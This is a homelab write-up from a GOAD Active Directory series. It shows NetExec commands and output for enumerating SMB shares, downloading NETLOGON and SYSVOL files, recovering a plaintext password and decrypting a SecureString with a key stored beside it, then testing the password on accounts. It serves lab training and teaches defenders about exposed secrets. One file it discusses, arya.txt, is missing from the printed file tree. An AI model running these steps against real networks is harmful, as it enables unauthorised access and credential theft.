---
title: SMB Enumeration (GOAD Part 3)
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
## Summary 

In Part 2 of the GOAD series, I recovered several valid credentials and mapped both domains with `BloodHound`. This post shows how I used those credentials to search the domain's SMB shares (shared folders on the network) for sensitive data left lying around. **I found 2 more passwords and other sensitive information that gave me a path to owning the domain.**

To outline, in this post I:
1. Identify what shares a compromised account can access
2. Download those shares locally using `NetExec`
3. Recover high-value credentials from poorly secured secrets

## Identifying Accessible Shares

With `brandon.stark`'s credentials, I first listed which shares I could reach on the two north-domain hosts:

```bash
$ nxc smb 192.168.56.11 192.168.56.22 -u brandon.stark -p iseedeadpeople --shares
```

```console
--snip
SMB  192.168.56.22  445  CASTELBLACK   [*] Enumerated shares
SMB  192.168.56.22  445  CASTELBLACK   Share      Permissions   Remark
SMB  192.168.56.22  445  CASTELBLACK   -----      -----------   ------
SMB  192.168.56.22  445  CASTELBLACK   ADMIN$                   Remote Admin
SMB  192.168.56.22  445  CASTELBLACK   all        READ,WRITE    Basic RW share for all
SMB  192.168.56.22  445  CASTELBLACK   C$                       Default share
SMB  192.168.56.22  445  CASTELBLACK   IPC$       READ          Remote IPC
SMB  192.168.56.22  445  CASTELBLACK   public     READ,WRITE    Basic Read share for all domain users
SMB  192.168.56.11  445  WINTERFELL    [*] Enumerated shares
SMB  192.168.56.11  445  WINTERFELL    Share      Permissions   Remark
SMB  192.168.56.11  445  WINTERFELL    -----      -----------   ------
SMB  192.168.56.11  445  WINTERFELL    ADMIN$                   Remote Admin
SMB  192.168.56.11  445  WINTERFELL    C$                       Default share
SMB  192.168.56.11  445  WINTERFELL    IPC$       READ          Remote IPC
SMB  192.168.56.11  445  WINTERFELL    NETLOGON   READ          Logon server share
SMB  192.168.56.11  445  WINTERFELL    SYSVOL     READ          Logon server share
--snip--
```

`CASTELBLACK` exposes an `all` and a `public` share, both readable and writable by any domain user. `WINTERFELL`, a domain controller, exposes the standard `NETLOGON` and `SYSVOL` shares, which hold logon scripts and group policy, exactly the kind of place admins leave things they shouldn't.

## Downloading the Shares with `spider_plus`

`NetExec` has a module called `spider_plus` that walks every readable share, lists each file, and, with the `-o` options below, downloads everything locally so I don't have to sift through a live SMB connection:

```bash
$ nxc smb 192.168.56.11 192.168.56.22 -u brandon.stark -p 'iseedeadpeople' -d north.sevenkingdoms.local -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=/home/kali/GOAD/loot/shares
```

```text
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [+] Saved share-file metadata to "/home/kali/GOAD/loot/shares/192.168.56.22.json".
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Shares:           5 (ADMIN$, all, C$, IPC$, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Readable Shares:  3 (all, IPC$, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] SMB Writable Shares:  2 (all, public)
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] Total files found:    0
SPIDER_PLUS  192.168.56.22  445  CASTELBLACK  [*] Downloads successful: 0
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [+] Saved share-file metadata to "/home/kali/GOAD/loot/shares/192.168.56.11.json".
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] SMB Shares:           5 (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] SMB Readable Shares:  3 (IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] Total files found:    12
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] File unique exts:     5 (pol, ps1, cmt, ini, inf)
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [*] Downloads successful: 12
SPIDER_PLUS  192.168.56.11  445  WINTERFELL   [+] All files processed successfully.
```

It pulled 12 files from `WINTERFELL`'s logon shares. A look at the download tree showed the layout:

```console
$ tree
.
├── NETLOGON
│   ├── script.ps1
│   └── secret.ps1
└── SYSVOL
    └── north.sevenkingdoms.local
        ├── Policies
        │   ├── {31B2F340-016D-11D2-945F-00C04FB984F9}
        │   │   ├── GPT.INI
        │   │   └── MACHINE
        │   │       └── Microsoft
        │   │           └── Windows NT
        │   │               └── SecEdit
        │   │                   └── GptTmpl.inf
        │   ├── {6AC1786C-016F-11D2-945F-00C04FB984F9}
        │   │   ├── GPT.INI
        │   │   └── MACHINE
        │   │       └── Microsoft
        │   │           └── Windows NT
        │   │               └── SecEdit
        │   │                   └── GptTmpl.inf
        │   └── {E6B3E10B-FCEE-4C12-B741-DCC44C2367A2}
        │       ├── GPO.cmt
        │       ├── GPT.INI
        │       ├── Machine
        │       │   └── Registry.pol
        │       └── User
        │           └── Registry.pol
        └── scripts
            ├── script.ps1
            └── secret.ps1

19 directories, 12 files
```

## Hunting Through the Files

Three files stood out: `arya.txt`, `script.ps1`, and `secret.ps1`.

### `arya.txt` - a planted hint

```text
Subject: Quick Departure

Hey Arya,

I hope this message finds you well. Something urgent has come up, and I have to leave for a while. Don't worry; I'll be back soon.

I left a little surprise for you in your room – the sword You've named "Needle." It felt fitting, given your skills. Take care of it, and it'll take care of you.

I'll explain everything when I return. Until then, stay sharp, sis.

Best,
John  
```

The note names a sword, "Needle." Themed labs often hide passwords in flavor text, so I added `Needle` to my wordlist as a candidate.

### `script.ps1` - cleartext credentials

```powershell
# fake script in netlogon with creds
$task = '/c TODO'
$taskName = "fake task"
$user = "NORTH\jeor.mormont"
$password = "_L0ngCl@w_"

# passwords in sysvol still ...
```

This one needed no cracking at all: a username and password sitting in plaintext for `NORTH\jeor.mormont` (`_L0ngCl@w_`).


### `secret.ps1` - an encrypted secret


```powershell
# cypher script
# $domain="sevenkingdoms.local"
# $EncryptionKeyBytes = New-Object Byte[] 32
# [Security.Cryptography.RNGCryptoServiceProvider]::Create().GetBytes($EncryptionKeyBytes)
# $EncryptionKeyBytes | Out-File "encryption.key"
# $EncryptionKeyData = Get-Content "encryption.key"
# Read-Host -AsSecureString | ConvertFrom-SecureString -Key $EncryptionKeyData | Out-File -FilePath "secret.encrypted"

# secret stored :
$keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, 55, 164, 28, 75, 132, 143, 71, 62, 191, 211, 61, 154, 61, 216, 91
$secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEAcgBFAEIAYQB2AEEAPQA9AHwAZQAwADgANAA2ADQAMABiADYANAAwADYANgA1ADcANgAxAGIAMQBhAGQANQBlAGYAYQBiADQAYQA2ADkAZgBlAGQAMQAzADAANQAyADUAMgAyADYANAA3ADAAZABiAGEAOAA0AGUAOQBkAGMAZABmAGEANAAyADkAZgAyADIAMwA="

# T.L. 
```

At first glance this is more careful: `$secret` is encrypted with AES-256 via PowerShell's `ConvertFrom-SecureString`. The flaw is `$keyData`, the 32-byte (256-bit) key, stored in the same file. Encryption is only as strong as the secrecy of the key, and this key wasn't secret. With both halves, I decrypted it:

```powershell
PS> $keyData = 177, 252, 228, 64, 28, 91, 12, 201, 20, 91, 21, 139, 255, 65, 9, 247, 41, ...
PS> $secret="76492d1116743f0423413b16050a5345MgB8AGkAcwBDACsAUwArADIAcABRAEcARABnAGYAMwA3AEEA..."
PS> ConvertTo-SecureString $secret -Key $keyData | ConvertFrom-SecureString -AsPlainText
powerkingftw135
```

That returned the password `powerkingftw135`.

## Identifying the Account: Who Is T.L.?

The `# T.L.` comment pointed at an owner. Scanning the user list from `BloodHound`, two accounts fit: `tywin.lannister` and `tyron.lannister`. I tested the recovered password against both:

```bash
$ nxc smb 192.168.56.10 -u tyron.lannister -p powerkingftw135
```

```console
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [-] sevenkingdoms.local\tyron.lannister:powerkingftw135
```

```bash
$ nxc smb 192.168.56.10 -u tywin.lannister -p powerkingftw135
```

```console
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\tywin.lannister:powerkingftw135
```

`tyron.lannister` failed; `tywin.lannister` succeeded. The secret belonged to `tywin.lannister`. That's one more compromised account. 

---

> With `tywin.lannister`'s password recovered, `BloodHound` reveals a path to fully compromising the root domain `sevenkingdoms.local`. I'll exploit it in the next post.
